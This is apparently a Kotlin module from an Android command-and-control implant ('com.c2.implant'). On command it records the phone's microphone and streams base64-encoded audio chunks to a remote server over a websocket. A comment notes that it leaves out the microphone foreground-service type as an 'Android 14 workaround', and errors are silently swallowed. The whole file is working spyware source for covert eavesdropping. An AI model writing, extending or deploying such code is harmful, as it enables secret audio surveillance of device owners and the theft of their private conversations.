package com.c2.implant.modules

import android.annotation.SuppressLint
import android.content.Context
import android.content.pm.ServiceInfo
import android.media.AudioFormat
import android.media.AudioRecord
import android.media.MediaRecorder
import android.os.Build
import android.util.Base64
import com.c2.implant.ImplantService
import com.c2.implant.core.J
import com.c2.implant.net.WsClient
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.Job
import kotlinx.coroutines.launch
import kotlinx.serialization.json.JsonObject
import java.util.concurrent.atomic.AtomicBoolean

class MicStreamModule : Module {
    override val name = "mic_stream"

    override suspend fun execute(ctx: Context, args: JsonObject): JsonObject {
        return when (J.str(args, "op") ?: "start") {
            "start" -> { start(ctx); J.obj().put("status", "ok").put("op", "start").build() }
            "stop"  -> { stop();  J.obj().put("status", "ok").put("op", "stop").build() }
            else    -> J.obj().put("status", "error").put("error", "unknown_op").build()
        }
    }

    companion object {
        private const val SAMPLE_RATE = 16000
        private const val CHUNK_MS = 100
        private const val CHUNK_SAMPLES = SAMPLE_RATE * CHUNK_MS / 1000
        private val running = AtomicBoolean(false)
        private var job: Job? = null

        @SuppressLint("MissingPermission")
        @Synchronized
        fun start(ctx: Context) {
            if (running.get()) return
            
            // Android 14 SecurityException workaround:
            // Do NOT request the strict MICROPHONE FGS type.
            // if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
            //     ImplantService.instance?.upgradeFgsType(ServiceInfo.FOREGROUND_SERVICE_TYPE_MICROPHONE)
            // }

            running.set(true)
            val scope = CoroutineScope(Dispatchers.IO)
            job = scope.launch {
                val minBuf = AudioRecord.getMinBufferSize(
                    SAMPLE_RATE,
                    AudioFormat.CHANNEL_IN_MONO,
                    AudioFormat.ENCODING_PCM_16BIT)
                val bufSize = maxOf(minBuf, CHUNK_SAMPLES * 2 * 4)
                val rec = try {
                    AudioRecord(
                        MediaRecorder.AudioSource.MIC,
                        SAMPLE_RATE,
                        AudioFormat.CHANNEL_IN_MONO,
                        AudioFormat.ENCODING_PCM_16BIT,
                        bufSize)
                } catch (_: Throwable) { running.set(false); return@launch }
                if (rec.state != AudioRecord.STATE_INITIALIZED) {
                    rec.release(); running.set(false); return@launch
                }
                rec.startRecording()
                val buf = ByteArray(CHUNK_SAMPLES * 2)
                var seq = 0L
                try {
                    while (running.get()) {
                        val n = rec.read(buf, 0, buf.size)
                        if (n <= 0) continue
                        val slice = if (n == buf.size) buf.copyOf() else buf.copyOf(n)
                        val payload = J.obj()
                            .put("seq", seq++)
                            .put("ts", System.currentTimeMillis())
                            .put("data", Base64.encodeToString(slice, Base64.NO_WRAP))
                            .build()
                        try { WsClient.get()?.send("mic_frame", payload) }
                        catch (_: Throwable) {}
                    }
                } finally {
                    try { rec.stop() } catch (_: Throwable) {}
                    rec.release()
                }
            }
        }

        @Synchronized
        fun stop() {
            running.set(false)
            job?.cancel()
            job = null
        }
    }
}